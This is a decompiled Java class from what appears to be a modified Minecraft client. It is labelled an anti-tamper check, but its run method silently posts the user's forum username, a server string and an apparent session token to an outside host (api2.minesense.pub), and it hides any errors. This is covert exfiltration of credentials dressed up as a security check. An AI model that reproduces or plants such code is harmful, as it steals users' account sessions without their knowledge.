package net.minecraft.client.multiplayer;

import client.util.HttpUtil;
import exhibition.Client;
import exhibition.util.security.Connection;
import net.minecraft.client.Minecraft;

public class AntiTamperCheckThread extends Thread {
   String O;

   AntiTamperCheckThread(GuiConnecting var1, String var2) {
      this.O = var2;
   }

   public void run() {
      Connection var1 = Connection.computeConnection_5("https://api2.minesense.pub/hubert");

      try {
         var1.computeConnection_2(new String[]{"weirdo", Client.getAuthenticatedUser().getForumUsername()});
         var1.computeConnection_2(new String[]{"snooping", this.O});
         var1.computeConnection_2(new String[]{"you", Minecraft.getMinecraft().session.N()});
         HttpUtil.processConnection(var1);
      } catch (Exception var3) {
      }

   }
}
